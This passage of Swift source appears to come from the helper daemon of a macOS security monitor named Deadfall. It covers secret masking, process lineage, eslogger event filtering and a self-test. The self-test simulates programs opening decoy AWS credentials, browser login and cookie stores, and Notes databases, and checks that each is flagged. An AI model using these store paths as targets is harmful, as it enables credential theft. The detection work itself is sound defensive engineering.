            if s.contains(" ") { s = Mask.sub(Mask.inline, Mask.sub(Mask.piped, s, "$1••• $2"), "$1•••") }
            if ["-u", "--user", "-U", "--proxy-user"].contains(prev) { s = Mask.sub(Mask.userpass, s, "$1•••") }
            if s.contains("=") { s = Mask.sub(Mask.assigned, s, "$1•••") }
            if s.contains("://") { s = Mask.sub(Mask.userinfo, s, "$1•••@") }
            if s.contains(":") { s = Mask.sub(Mask.header, s, "$1•••") }
            if s.count >= 20 { s = Mask.sub(Mask.shapes, s, "•••") }
            // A long opaque string that mixes cases and digits, and isn't a path: a key of some kind.
            if s.count >= 40, !s.hasPrefix("/"), !s.hasPrefix("~"), Mask.hits(Mask.opaque, s),
               s.contains(where: \.isUppercase), s.contains(where: \.isLowercase), s.contains(where: \.isNumber) {
                s = "•••"
            }
        }
        if arg.unicodeScalars.count > 160 && s != "•••" { s = String(String.UnicodeScalarView(s.unicodeScalars.prefix(160))) + "…" }
        if total > 800 { out.append("…and \(args.count - k) more"); break }
        total += s.unicodeScalars.count
        out.append(s)
    }
    return out
}

func xattr(_ path: String, _ name: String) -> Data? {
    let n = getxattr(path, name, nil, 0, 0, XATTR_NOFOLLOW)
    guard n > 0 else { return nil }
    var buf = [UInt8](repeating: 0, count: n)
    return getxattr(path, name, &buf, n, 0, XATTR_NOFOLLOW) == n ? Data(buf) : nil
}

/// Where a program was downloaded from: its quarantine stamp, and the address the browser saved, on the file or its app.
func downloadOrigin(_ exe: String) -> (quarantine: String?, from: String?) {
    var paths = [exe]
    if let r = exe.range(of: ".app/") { paths.append(String(exe[..<r.lowerBound]) + ".app") }       // the outer app, as downloaded
    var q: String?, from: String?
    for p in paths {
        q = q ?? xattr(p, "com.apple.quarantine").map { String(decoding: $0, as: UTF8.self) }
        from = from ?? xattr(p, "com.apple.metadata:kMDItemWhereFroms")
            .flatMap { (try? PropertyListSerialization.propertyList(from: $0, format: nil)) as? [String] }?.first.map { masked([$0])[0] }
    }
    return (q, from)
}

/// Signers by file and version, so a burst of catches from one program checks its signature once.
var signers: [String: String] = [:]
func signerLabel(_ path: String) -> String {
    var st = stat()
    guard !path.isEmpty, lstat(path, &st) == 0 else { return "gone" }
    let key = "\(path)|\(st.st_ino)|\(st.st_ctimespec.tv_sec).\(st.st_ctimespec.tv_nsec)"
    if let s = signers[key] { return s }
    if signers.count > 512 { signers = [:] }
    // Limit: quick, so a program changed after signing still shows its signer's name here; catching that is the scanner's job.
    let s = signer(path, quick: true) ?? "unsigned"
    signers[key] = s
    return s
}

/// Programs already read, by pid, start time and path, so a burst of catches from one process tree reads each once.
var storyNodes: [String: [String: Any]] = [:]

/// One running process as the storyline records it, and its parent. Full info needs root for other users' processes;
/// short info still gives the name and parent, so the self-test, run as you, gets up to launchd too.
func storyNode(_ pid: Int32) -> (node: [String: Any], ppid: Int32)? {
    func text<T>(_ t: T) -> String { withUnsafeBytes(of: t) { String(decoding: $0.prefix { $0 != 0 }, as: UTF8.self) } }
    var info = proc_bsdinfo(), short = proc_bsdshortinfo()
    let full = proc_pidinfo(pid, PROC_PIDTBSDINFO, 0, &info, Int32(MemoryLayout<proc_bsdinfo>.size)) == Int32(MemoryLayout<proc_bsdinfo>.size)
    guard full || proc_pidinfo(pid, PROC_PIDT_SHORTBSDINFO, 0, &short, Int32(MemoryLayout<proc_bsdshortinfo>.size)) == Int32(MemoryLayout<proc_bsdshortinfo>.size)
    else { return nil }
    let exe = execPath(pid), ppid = Int32(bitPattern: full ? info.pbi_ppid : short.pbsi_ppid)
    let key = full ? "\(pid)|\(info.pbi_start_tvsec).\(info.pbi_start_tvusec)|\(exe)" : ""
    if let n = storyNodes[key] { return (n, ppid) }
    var n: [String: Any] = ["pid": Int(pid), "name": exe.isEmpty ? text(full ? info.pbi_comm : short.pbsi_comm) : (exe as NSString).lastPathComponent,
                            "exe": exe, "signer": exe.isEmpty ? "unknown" : signerLabel(exe)]
    if full { n["started"] = iso.string(from: Date(timeIntervalSince1970: TimeInterval(info.pbi_start_tvsec))) }
    let args = masked(procArgs(pid))
    if !args.isEmpty { n["args"] = args }
    let (q, from) = downloadOrigin(exe)
    if let q { n["quarantine"] = q }
    if let from { n["from"] = from }
    if full {
        if storyNodes.count > 256 { storyNodes = [:] }
        storyNodes[key] = n
    }
    return (n, ppid)
}

/// The programs that led to `p`, launchd first and `p` last, plus the one macOS holds responsible when it isn't among them.
/// A program already gone (an alert about a tool that ran for a millisecond) is described from the event, and the
/// walk goes on from its parent.
func storyline(_ p: Proc) -> (chain: [[String: Any]], responsible: [String: Any]?) {
    var out: [[String: Any]] = [], pid = p.pid, seen = Set<Int32>()
    if p.pid > 0, !p.exe.isEmpty, execPath(p.pid) != p.exe {
        out.append(["pid": Int(p.pid), "name": p.name, "exe": p.exe, "gone": true,
                    "signer": p.platform ? "apple" : p.teamID.isEmpty ? signerLabel(p.exe) : p.teamID])
        seen.insert(p.pid)
        pid = p.ppid
    }
    while pid > 0, out.count < 32, seen.insert(pid).inserted, let (n, parent) = storyNode(pid) {
        out.append(n)
        pid = parent
    }
    // Caught starting: the arguments the kernel recorded then, not what the program says now. It can rewrite its own.
    if let a = p.args, out.first?["pid"] as? Int == Int(p.pid) { out[0]["args"] = masked(a) }
    let r = p.responsible > 1 && !seen.contains(p.responsible) ? storyNode(p.responsible)?.node : nil
    return (out.reversed(), r)
}

/// Held while a storyline is being read, so only one runs at a time and one that's stuck isn't queued behind. The look
/// for staged files has its own: one that ran long cost the catch its storyline. So do the reads a rule makes as an exec is
/// judged (the script osascript was handed, the folder a browser is told to use): a file there can sit on a stalled disk.
let storyFree = DispatchSemaphore(value: 1), stageFree = DispatchSemaphore(value: 1), scriptFree = DispatchSemaphore(value: 1)
let pathFree = DispatchSemaphore(value: 1), xattrFree = DispatchSemaphore(value: 1), profileFree = DispatchSemaphore(value: 1)

/// Whether the volume a /Volumes path is on was mounted quarantined, as a downloaded disk image is: from the table of
/// mounts macOS keeps, never asking the disk, which may have stopped answering.
func mountQuarantined(_ path: String) -> Bool {
    let n = getfsstat(nil, 0, MNT_NOWAIT)
    guard n > 0 else { return false }
    var mounts = Array<statfs>(repeating: statfs(), count: Int(n) + 4)
    let got = Int(max(getfsstat(&mounts, Int32(MemoryLayout<statfs>.stride * mounts.count), MNT_NOWAIT), 0))
    let key = path.lowercased()
    return mounts.prefix(got).contains { fs in
        var fs = fs
        let on = withUnsafeBytes(of: &fs.f_mntonname) { String(decoding: $0.prefix { $0 != 0 }, as: UTF8.self) }.lowercased()
        return on.hasPrefix("/volumes/") && key.hasPrefix(on + "/") && fs.f_flags & UInt32(MNT_QUARANTINE) != 0
    }
}

/// A path a command line names, with its "." and ".." worked out. For a ".." NSString looks at the disk, which can stop
/// answering: then as text alone.
func settled(_ p: String) -> String {
    bounded(0.3, gate: pathFree) { (p as NSString).standardizingPath } ?? URL(fileURLWithPath: p, isDirectory: false).standardized.path
}

/// Runs `work` off the event loop and waits `within` seconds for it; nil when it takes longer, or when the one before
/// it is still stuck (on a network disk that stopped answering, say). The event loop must always go on to the next event.
func bounded<T>(_ within: TimeInterval, gate: DispatchSemaphore = storyFree, _ work: @escaping () -> T) -> T? {
    guard gate.wait(timeout: .now()) == .success else { return nil }
    let done = DispatchSemaphore(value: 0)
    var out: T?
    DispatchQueue.global().async { out = work(); gate.signal(); done.signal() }
    return done.wait(timeout: .now() + within) == .success ? out : nil
}

// MARK: - Stream

/// Byte patterns that make a line worth decoding. Everything else is skipped with memmem,
/// which keeps the cost of watching every file open on the system low.
func needles(_ cfg: Config) -> Needles {
    // Deadfall's own pieces, for the tamper rules. Never the whole data folder: caged apps work in there.
    let data = (cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/") + "Library/Application Support/Deadfall"
    let own = [helperPath, plistPath, incidentsPath, statusPath, rootSettingsPath, markerPath, supportDir + "\"",
               data + "\"", data + "/deadfall.sqlite", data + "/Rules", data + "/Quarantine"] + (cfg.app.isEmpty ? [] : [cfg.app])
        // Renaming onto a path that doesn't exist yet names its folder and file apart: {"dir":{"path":"/Applications"},"filename":"Deadfall.app"}
        + [helperPath, plistPath, cfg.app].filter { !$0.isEmpty }.map { "\"" + ($0 as NSString).lastPathComponent + "\"" }
    var n = Array(cfg.decoys) + cfg.guards.map(\.root) + Engine.credentialFiles + own
        + watchedEvents.filter { !fileEvents.contains($0) }.map { "\"\($0)\"" }
    n += n.map { $0.replacingOccurrences(of: "/", with: "\\/") }            // JSON may escape slashes
    return Needles(n.map { Array($0.utf8) })
}

/// Byte strings looked for in every line eslogger writes, all in one pass. A memmem for each of a hundred of them, on every
/// file opened and closed, kept the helper near a whole core while the Mac was busy, and events backed up behind it.
/// Each position's last four bytes are looked up in a bitmap made from the strings' last four bytes; only a hit is compared
/// in full. The answer is the same as a memmem for each string.
struct Needles {
    private let tails: [UInt32: [[UInt8]]], short: [[UInt8]], bits: [UInt64]

    init(_ strings: [[UInt8]]) {
        var tails: [UInt32: [[UInt8]]] = [:], short: [[UInt8]] = [], bits = [UInt64](repeating: 0, count: 1 << 12)
        for n in Set(strings) where !n.isEmpty {
            guard n.count >= 4 else { short.append(n); continue }
            let k = n.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: n.count - 4, as: UInt32.self) }
            tails[k, default: []].append(n)
            let b = Self.slot(k)
            bits[b >> 6] |= 1 << (b & 63)
        }
        (self.tails, self.short, self.bits) = (tails, short, bits)
    }

    var count: Int { tails.values.reduce(short.count) { $0 + $1.count } }

    @inline(__always) private static func slot(_ k: UInt32) -> Int { Int((k &* 0x9E37_79B1) >> 14) }      // 2^18 bits

    func any(_ line: UnsafePointer<CChar>, _ len: Int) -> Bool {
        for n in short where n.withUnsafeBytes({ memmem(line, len, $0.baseAddress, n.count) != nil }) { return true }
        guard len >= 4, !tails.isEmpty else { return false }
        let p = UnsafeRawPointer(line)
        return bits.withUnsafeBufferPointer { bits in
            for end in 4...len {
                let k = p.loadUnaligned(fromByteOffset: end - 4, as: UInt32.self), b = Self.slot(k)
                guard bits[b >> 6] & (1 << (b & 63)) != 0, let found = tails[k] else { continue }
                for n in found where n.count <= end && n.withUnsafeBytes({ memcmp(p + (end - n.count), $0.baseAddress!, n.count) }) == 0 {
                    return true
                }
            }
            return false
        }
    }
}

func interesting(_ line: UnsafePointer<CChar>, _ len: Int, _ needles: Needles) -> Bool { needles.any(line, len) }

/// Whether a string holds another, byte for byte: Foundation's contains took a quarter of a second on a megabyte command line.
func has(_ s: String, _ part: String) -> Bool {
    var s = s, part = part
    return s.withUTF8 { h in part.withUTF8 { n in h.count >= n.count && (n.isEmpty || memmem(h.baseAddress!, h.count, n.baseAddress!, n.count) != nil) } }
}

/// Close events matter only when they land in the user's folders; changes, only in startup places, wallet apps and permission
/// records, and only when something was written: a close that wrote nothing isn't one.
typealias WriteNeedles = (close: Needles, roots: Needles, changes: Needles, watched: Needles, moves: Needles, holders: Needles)
func writeNeedles(_ e: Engine) -> WriteNeedles {
    func plain(_ a: [String]) -> Needles { Needles(a.map { Array($0.utf8) }) }
    func escaped(_ a: [String]) -> Needles { plain(a + a.map { $0.replacingOccurrences(of: "/", with: "\\/") }) }
    return (plain(["\"close\""]), escaped(e.protectedRoots),
            plain(["\"modified\":true", "\"rename\"", "\"link\"", "\"clone\"", "\"truncate\""]), escaped(e.watchedNeedles),
            // The everyday folders themselves too, exactly (the closing quote): moving ~/Library/Application Support moves every store in it.
            plain(["\"rename\"", "\"link\"", "\"clone\""]), escaped(e.holders + e.everyday.map { $0 + "\"" }))
}

/// Deletes matter only inside a Time Machine backup.
let backupNeedles: (unlink: Needles, roots: Needles) = (Needles([Array("\"unlink\"".utf8)]),
    Needles(["Backups.backupdb/", "Backups.backupdb\\/", ".backupbundle/", ".backupbundle\\/", ".sparsebundle/", ".sparsebundle\\/"].map { Array($0.utf8) }))

/// A line's "event" object, up to the "process" object if that comes after it: where a file event names its files. Places are
/// looked for only there, or every write by an app in /Applications, or by a tool in your Documents, would be decoded. A key
/// can't occur inside a string, where every quote is escaped.
func eventPart(_ line: UnsafePointer<CChar>, _ len: Int) -> (UnsafePointer<CChar>, Int) {
    func find(_ s: String, _ from: UnsafePointer<CChar>, _ n: Int) -> UnsafePointer<CChar>? {
        s.withCString { memmem(from, n, $0, strlen($0)) }.map { UnsafePointer($0.assumingMemoryBound(to: CChar.self)) }
    }
    guard let start = find("\"event\":{", line, len) else { return (line, len) }
    let rest = len - (start - line)
    return (start, find("\"process\":{", start, rest).map { $0 - start } ?? rest)
}

/// Whether a line is worth decoding: it names something of Deadfall's or a decoy, it's an event that always counts, or it's a
/// write or delete in a place that's watched. All of it in the event object: Deadfall's app as the process doing it made
/// every file a scan opens worth decoding, and the scan backed up everyone else's events behind it.
func worthReading(_ line: UnsafePointer<CChar>, _ n: Int, _ pats: Needles, _ w: WriteNeedles) -> Bool {
    let (event, m) = eventPart(line, n)
    if interesting(event, m, pats) { return true }
    let close = interesting(line, n, w.close), change = interesting(line, n, w.changes), unlink = interesting(line, n, backupNeedles.unlink)
    guard close || change || unlink else { return false }
    return (close && interesting(event, m, w.roots)) || (change && interesting(event, m, w.watched)) || (unlink && interesting(event, m, backupNeedles.roots))
        || (change && interesting(event, m, w.moves) && (interesting(event, m, w.holders) || interesting(event, m, w.roots)))
}

var liveSources: [AnyObject] = []         // dispatch sources run() keeps for its whole life
/// When the event loop started on the line it's working on, or 0 while it waits for the next: the heartbeat reads it.
let loopLock = NSLock()
var busySince: Double = 0

/// An event's global_seq_num, read straight from the line: it's near the start, before the process and event objects,
/// and a key can't occur inside a string, where every quote is escaped.
func seqNum(_ line: UnsafePointer<CChar>, _ n: Int) -> UInt64? {
    let key = "\"global_seq_num\":"
    guard let at = key.withCString({ memmem(line, min(n, 512), $0, strlen($0)) }) else { return nil }
    var p = UnsafePointer<CChar>(at.assumingMemoryBound(to: CChar.self)) + key.utf8.count
    let end = line + n
    var v: UInt64 = 0, digits = 0
    while p < end, p.pointee >= 48, p.pointee <= 57, digits < 19 { v = v * 10 + UInt64(p.pointee - 48); p += 1; digits += 1 }
    return digits > 0 ? v : nil
}
/// When a tamper rule last caught something stopping this helper. A SIGTERM right then isn't obeyed.
var refusedStop = Date.distantPast

func run(_ cfg: Config) -> Never {
    try? FileManager.default.createDirectory(atPath: supportDir, withIntermediateDirectories: true,
                                             attributes: [.posixPermissions: 0o755])
    guard supportDirIsSafe() else {
        FileHandle.standardError.write("deadfalld: \(supportDir) is not a root-owned directory; refusing to write there\n".data(using: .utf8)!)
        sleep(10); exit(78)
    }
    let engine = Engine(cfg: cfg)
    engine.rememberFootholds()          // first: it finds the files your shell files source, which the patterns watch
    let pats = needles(cfg), writePats = writeNeedles(engine), btmPats = Needles([Array("\"btm_launch_item_".utf8)])
    restoreFrozenGroups()
    refreshStartup(cfg)
    loadKnownStartup()
    // Earlier versions left these readable by every account on the Mac: what ran in yours, your guards and trusted apps.
    let archives = ((try? FileManager.default.contentsOfDirectory(atPath: supportDir)) ?? []).filter { $0.hasPrefix("incidents-") }.map { supportDir + "/" + $0 }
    for f in [incidentsPath, rootSettingsPath, "/Library/Logs/deadfalld.log"] + archives { privatize(f, uid: cfg.uid) }

    #if DEADFALL_ES
    let issue = NativeAccess.start(cfg)
    problemLock.withLock { preventionProblem = issue }
    #else
    if !cfg.prevent.isEmpty { preventionProblem = "This helper has no native access authorization. Monitoring continues." }
    #endif
    let es = Process()
    es.executableURL = URL(fileURLWithPath: "/usr/bin/eslogger")
    es.arguments = watchedEvents
    let out = Pipe(), err = Pipe()
    es.standardOutput = out
    es.standardError = err
    do { try es.run() } catch { writeStatus("error", "\(error)"); sleep(10); exit(1) }
    esPID = es.processIdentifier
    writeStatus("starting")
    var errText = ""
    DispatchQueue.global().async {
        errText = String(decoding: err.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
    }

    // A heartbeat: the app counts protection as on only while this is fresh, so a helper that was killed, paused or
    // booted out can't leave "running" behind. It also wakes eslogger if something paused it, which blinds Deadfall silently,
    // and the app, which would keep every alert to itself. Wall-clock time, so it beats right after the Mac wakes.
    let beat = DispatchSource.makeTimerSource(queue: .global())
    beat.schedule(wallDeadline: .now() + 30, repeating: 30)
    var beats = 0
    beat.setEventHandler {
        guard es.isRunning else { return }
        // First: paused before its first event, it's also why nothing came.
        if stillFrozen(es.processIdentifier) {
            kill(es.processIdentifier, SIGCONT)
            recordAlert("Something paused Deadfall's event stream", "While it was paused, Deadfall saw nothing. Deadfall resumed it.", exe: "/usr/bin/eslogger")
            surfaceApp(cfg)
        }
        // Stuck on one event for a minute: the stream behind it isn't being read, so nothing new is seen. Not "running".
        loopLock.lock(); let busy = busySince, blind = seeing == nil; loopLock.unlock()
        if blind {
            writeStatus("stalled", "macOS hasn't sent Deadfall's helper anything since it started, so it isn't watching. Restart protection.")
            return
        }
        if busy > 0, Date().timeIntervalSince1970 - busy > 60 {
            writeStatus("stalled", "Deadfall's helper has been stuck on one event for over a minute, so it isn't seeing new ones. Restart protection.")
            return
        }
        writeStatus("running", problems() ?? appProblem(cfg) ?? "")
        beats += 1
        if beats % 20 == 0 { refreshStartup(cfg) }          // every ten minutes, besides each change to login items
        for pid in pids(named: "Deadfall") where execPath(pid) == engine.appExe && stillFrozen(pid) {
            kill(pid, SIGCONT)
            recordAlert("Something paused Deadfall", "While it was paused, Deadfall couldn't alert you. Deadfall resumed it.", exe: engine.appExe)
        }
        // macOS's notification agents, paused by a way the event stream didn't show: they carry Deadfall's alerts too.
        for name in Engine.notifiers {
            for pid in pids(named: name) where sealed(execPath(pid)) && stillFrozen(pid) {
                kill(pid, SIGCONT)
                recordAlert("Something paused your Mac's notifications", "While \(name) was paused, you couldn't see notifications, Deadfall's included, or macOS's notice of a new login item. Deadfall resumed it.", exe: execPath(pid))
            }
        }
    }
    beat.resume()
    liveSources.append(beat)
    // Stopped the normal way (turned off, or switched off in Login Items): say so, so the app doesn't show a stale "running".
    signal(SIGTERM, SIG_IGN)
    let term = DispatchSource.makeSignalSource(signal: SIGTERM, queue: .global())
    term.setEventHandler {
        // Give the event loop a second to see who sent it: launchd turning protection off is obeyed, a caught tamperer isn't.
        // Limit: if events are backed up more than that, it quits anyway; KeepAlive starts it again and the app notices.
        DispatchQueue.global().asyncAfter(deadline: .now() + 1) {
            guard Date().timeIntervalSince(refusedStop) > 3 else { return }
            writeStatus("stopped", "Something stopped the helper."); es.terminate(); exit(0)
        }
    }
    term.resume()
    liveSources.append(term)

    guard let fp = fdopen(out.fileHandleForReading.fileDescriptor, "r") else { exit(1) }
    var buf: UnsafeMutablePointer<CChar>?
    var cap = 0, recheck = Date(), lastSeq: UInt64 = 0, dropped: UInt64 = 0, quietSince = Date(), warnedDrops = Date.distantPast
    while true {
        let n = getline(&buf, &cap, fp)
        if n < 0 { break }
        if seeing == nil {          // "running" once it really sees, not when eslogger has merely been up a while
            loopLock.lock(); seeing = Date(); loopLock.unlock()
            DispatchQueue.global().async { if es.isRunning { writeStatus("running", problems() ?? appProblem(cfg) ?? "") } }
        }
        // Each event's objects go with it: the loop never returns to a run loop that would free them.
        autoreleasepool {
            // macOS numbers every event it sends; a gap is events it dropped because they came faster than they were read.
            // Flooding the Mac with events to hide one in the gap is a way around any watcher: say when it happens.
            if let line = buf, let seq = seqNum(line, n) {
                if lastSeq > 0, seq > lastSeq + 1 { dropped += seq - lastSeq - 1 }
                lastSeq = seq
            }
            // Limit: runs between events, which never stop for long on a Mac; a timer would need the engine on its own queue.
            if -recheck.timeIntervalSinceNow > 30 {
                recheck = Date()
                if dropped > 100 { quietSince = recheck }
                let behind = dropped > 100 ? "macOS dropped \(dropped) events in the last half minute because they came faster than Deadfall could read them; anything in them went unseen." : ""
                if dropped > 5_000, recheck.timeIntervalSince(warnedDrops) > 3600 {
                    warnedDrops = recheck
                    recordAlert("Deadfall missed events", behind + " A flood of events can be a way to hide something in the gap.", exe: "/usr/bin/eslogger")
                }
                problemLock.lock()
                let was = streamProblem
                if !behind.isEmpty { streamProblem = behind } else if recheck.timeIntervalSince(quietSince) > 600 { streamProblem = "" }
                let changed = was != streamProblem
                problemLock.unlock()
                if changed { writeStatus("running", problems() ?? appProblem(cfg) ?? "") }
                dropped = 0
                for v in engine.recheck(now: recheck) { respond(cfg, Proc(pid: 0, exe: ""), v) }
                lineage.prune(now: recheck.timeIntervalSince1970)
                cageGroups = cageGroups.filter { killpg($0, 0) == 0 || errno == EPERM }
            }
            guard let line = buf, worthReading(line, n, pats, writePats) else { return }
            loopLock.lock(); busySince = Date().timeIntervalSince1970; loopLock.unlock()
            defer { loopLock.lock(); busySince = 0; loopLock.unlock() }
            if interesting(line, n, btmPats) { refreshStartup(cfg, after: 5) }
            let data = Data(bytes: line, count: n)
            guard let msg = (try? JSONSerialization.jsonObject(with: data)) as? [String: Any] else { return }
            if let born = lineage.note(msg) { adopt(born, now: Date().timeIntervalSince1970) }
            guard let (proc, verdict) = engine.evaluate(msg), proc.pid != getpid(), proc.pid != es.processIdentifier else { return }
            // The Startup page reads cron tables, at jobs and login hooks from the helper's dump: the alert points there.
            if verdict.rule == "startup-changed", Engine.cronRoots.contains(where: verdict.target.hasPrefix) || Engine.hookFiles.contains(verdict.target) {
                refreshStartup(cfg, after: 2)
            }
            respond(cfg, proc, verdict, at: startTime(msg["time"]))
        }
    }

    es.waitUntilExit()
    usleep(200_000)
    let lower = errText.lowercased()
    if lower.contains("full disk access") || lower.contains("not permitted") || lower.contains("tcc") {
        writeStatus("needs-full-disk-access", errText.trimmingCharacters(in: .whitespacesAndNewlines))
    } else {
        writeStatus("error", errText.isEmpty ? "eslogger exited (\(es.terminationStatus))" : errText)
    }
    sleep(10)              // launchd's KeepAlive restarts us; don't spin while access is missing
    exit(1)
}

// MARK: - Self-test (no root needed): `deadfalld --selftest`

func selftest() -> Never {
    var cfg = Config(["deadfalld", "--home", "/Users/u", "--decoy", "/Users/u/.aws/credentials"])
    cfg.uid = 501
    let e = Engine(cfg: cfg)
    var raised = Set<String>()                  // every rule the checks below set off, to prove each has plain words
    func noted(_ v: Verdict?) -> Verdict? { if let v { raised.insert(v.rule) }; return v }
    func open(_ exe: String, _ path: String, team: String = "", platform: Bool = false, ppid: Int = 1) -> Verdict? {
        noted(e.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform, "ppid": ppid],
                          "event": ["open": ["fflag": 1, "file": ["path": path]]]])?.1)
    }
    func exec(_ exe: String, _ args: [String], team: String = "", platform: Bool = true) -> Verdict? {
        noted(e.evaluate(["process": ["audit_token": ["pid": 1], "executable": ["path": "/bin/zsh"]],
                          "event": ["exec": ["target": ["audit_token": ["pid": 4242], "executable": ["path": exe],
                                                        "team_id": team, "is_platform_binary": platform], "args": args]]])?.1)
    }
    let chrome = "/Users/u/Library/Application Support/Google/Chrome/Default/Login Data"

    // Decoys
    precondition(open("/usr/bin/osascript", "/Users/u/.aws/credentials", platform: true)?.rule == "decoy")
    precondition(open("/tmp/evil", "/Users/u/.aws/credentials")?.freeze == true)
    precondition(open("/System/Library/Frameworks/CoreServices.framework/mdworker_shared", "/Users/u/.aws/credentials", platform: true) == nil)
    precondition(open("/tmp/mdworker", "/Users/u/.aws/credentials")?.rule == "decoy", "indexer name outside the sealed volume is not trusted")
    precondition(open("/System/Library/PrivateFrameworks/CloudDocsDaemon.framework/Versions/A/Support/bird", "/Users/u/.aws/credentials", platform: true) == nil,
                 "iCloud Drive syncing bait you placed in Documents isn't a theft")
    func scanned(es: Bool, euid: Int) -> Bool? {
        noted(e.evaluate(["process": ["audit_token": ["pid": 4242, "euid": euid], "executable": ["path": "/Library/Application Support/Vendor/scand"], "team_id": "VENDOR1234",
                                      "is_es_client": es, "ppid": 1], "event": ["open": ["fflag": 1, "file": ["path": "/Users/u/.aws/credentials"]]]])?.1)?.freeze
    }
    precondition(scanned(es: true, euid: 0) == false && scanned(es: false, euid: 0) == true && scanned(es: true, euid: 501) == true,
                 "another security tool's root scanner reading bait is an alert; the same program without its entitlement, or not as root, is frozen")
    precondition(exec("/usr/bin/open", ["open", "-g", "-a", "Google Chrome", "/Users/u/.aws/credentials"])?.rule == "decoy",
                 "a program asking an app to open the bait is caught itself, not the app it asked")
    // Browser credential stores
    precondition(open("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", chrome, team: "EQHXZ8M8AV") == nil)
    precondition(open("/usr/bin/sqlite3", chrome, platform: true)?.rule == "browser-credentials")
    precondition(open("/Users/u/Downloads/Installer.app/Contents/MacOS/Installer", chrome)?.freeze == true)
    precondition(open("/usr/libexec/someappleservice", chrome, platform: true) == nil)
    // A tool in the sealed system that a script started, or started and left for launchd to adopt, isn't a service; nor is a
    // file server, which reads for whoever logged in to it; nor Script Editor, which runs any script it's handed.
    precondition(open("/usr/libexec/someappleservice", chrome, platform: true, ppid: 900)?.rule == "browser-credentials"
                 && e.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": "/usr/libexec/someappleservice"], "is_platform_binary": true,
                                            "ppid": 1, "original_ppid": 900], "event": ["open": ["fflag": 1, "file": ["path": chrome]]]])?.1.rule == "browser-credentials"
                 && open("/usr/libexec/sftp-server", chrome, platform: true)?.freeze == true && open("/usr/sbin/httpd", chrome, platform: true)?.freeze == true
                 && open("/System/Applications/Utilities/Script Editor.app/Contents/MacOS/Script Editor", chrome, platform: true)?.freeze == true,
                 "only launchd's own services from the sealed system may read a store")
    let archiveUtility = "/System/Library/CoreServices/Applications/Archive Utility.app/Contents/MacOS/Archive Utility"
    precondition(open(archiveUtility, chrome, platform: true)?.freeze == true && open(archiveUtility, "/Users/u/.aws/credentials", platform: true)?.freeze == true,
                 "Archive Utility, which `open -a` starts through launchd, packing a browser's profile or a decoy")
    // Through a snapshot, a backup or the data volume's own path, it's the same file.
    precondition(open("/bin/cp", "/private/tmp/snap/Users/u/Library/Application Support/Google/Chrome/Default/Login Data", platform: true)?.rule == "browser-credentials"
                 && open("/tmp/evil", "/System/Volumes/Data/Users/u/.aws/credentials")?.rule == "decoy", "a snapshot's copy is your file too")
    // Only the browser's own app: not every program its developer signs.
    let edge = "/Users/u/Library/Application Support/Microsoft Edge/Default/Cookies"
    precondition(open("/Applications/Visual Studio Code.app/Contents/MacOS/Electron", edge, team: "UBF8T346G9")?.freeze == true
                 && open("/Applications/Microsoft Edge Beta.app/Contents/MacOS/Microsoft Edge Beta", edge, team: "UBF8T346G9") == nil
                 && open("/Users/u/Applications/Google Chrome Canary.app/Contents/MacOS/Google Chrome Canary",
                         "/Users/u/Library/Application Support/Google/Chrome Canary/Default/Login Data", team: "EQHXZ8M8AV") == nil
                 && open("/usr/bin/sqlite3", "/Users/u/Library/Application Support/Google/Chrome Canary/Default/Login Data", platform: true) != nil,
                 "a store is its browser's own")
    let arc = "/Users/u/Library/Application Support/Arc/User Data/Default/Cookies", notes = "/Users/u/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite"
    precondition(open("/Applications/Arc.app/Contents/MacOS/Arc", arc, team: "S6N382Y83G") == nil && open("/usr/bin/python3", arc, platform: true)?.freeze == true
                 && open("/tmp/Arc.app/Contents/MacOS/Arc", arc)?.freeze == true, "Arc's own, signed")
    let waterfox = "/Users/u/Library/Application Support/Waterfox/Profiles/a.default/logins.json"
    precondition(open("/tmp/Diagnostics.app/Contents/MacOS/x", chrome, team: "ABCDE12345")?.rule == "browser-credentials"
                 && open("/Users/u/Arcade.app/Contents/MacOS/x", "/Users/u/Library/Application Support/Firefox/Profiles/a/logins.json", team: "ABCDE12345") != nil
                 && open("/tmp/Arc Helper.app/Contents/MacOS/x", arc, team: "ABCDE12345")?.rule == "browser-credentials"
                 && open("/Applications/Dia.app/Contents/MacOS/Dia", chrome, team: "S6N382Y83G") == nil
                 && open("/Applications/Waterfox.app/Contents/MacOS/waterfox", chrome, team: "ABCDE12345")?.rule == "browser-credentials",
                 "a browser by its own name, not one that starts the same; one known only by its bundle reads its own store, never another's")
    precondition(open("/bin/cat", waterfox, platform: true)?.rule == "browser-credentials" && open("/Applications/Waterfox.app/Contents/MacOS/waterfox", waterfox, team: "ABCDE12345") == nil
                 && open("/bin/cat", "/Users/u/Library/Application Support/Yandex/YandexBrowser/Default/Ya Passman Data", platform: true)?.rule == "browser-credentials"
                 && open("/Applications/Yandex.app/Contents/MacOS/Yandex", "/Users/u/Library/Application Support/Yandex/YandexBrowser/Default/Ya Passman Data", team: "ABCDE12345") == nil,
                 "Waterfox's and Yandex's saved passwords: the browser's own, signed")
    precondition(open("/System/Applications/Notes.app/Contents/MacOS/Notes", notes, platform: true) == nil && open("/Applications/Obsidian.app/Contents/MacOS/Obsidian", notes, team: "6JSW4SJWN9") == nil
                 && open("/bin/cp", notes, platform: true)?.rule == "notes-grab" && open("/opt/homebrew/bin/node", notes, team: "HX7739G8FX")?.rule == "notes-grab",
                 "your notes: Notes, or an app you installed, never a script")
    let notesGuarded = Engine(cfg: Config(["deadfalld", "--home", "/Users/u",
        "--guard", #"{"label":"Apple Notes","root":"/Users/u/Library/Group Containers/group.com.apple.notes/","apps":[],"anySigned":false}"#]))
    func nopen(_ exe: String, team: String = "", platform: Bool = false) -> String? {
        noted(notesGuarded.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform, "ppid": 1],
                                     "event": ["open": ["fflag": 1, "file": ["path": notes]]]])?.1)?.rule
    }
    lastAppleScript = Date()
    let notesItself = nopen("/System/Applications/Notes.app/Contents/MacOS/Notes", platform: true)
    lastAppleScript = .distantPast
    precondition(nopen("/Applications/Obsidian.app/Contents/MacOS/Obsidian", team: "6JSW4SJWN9") == "guarded-file" && notesItself == nil,
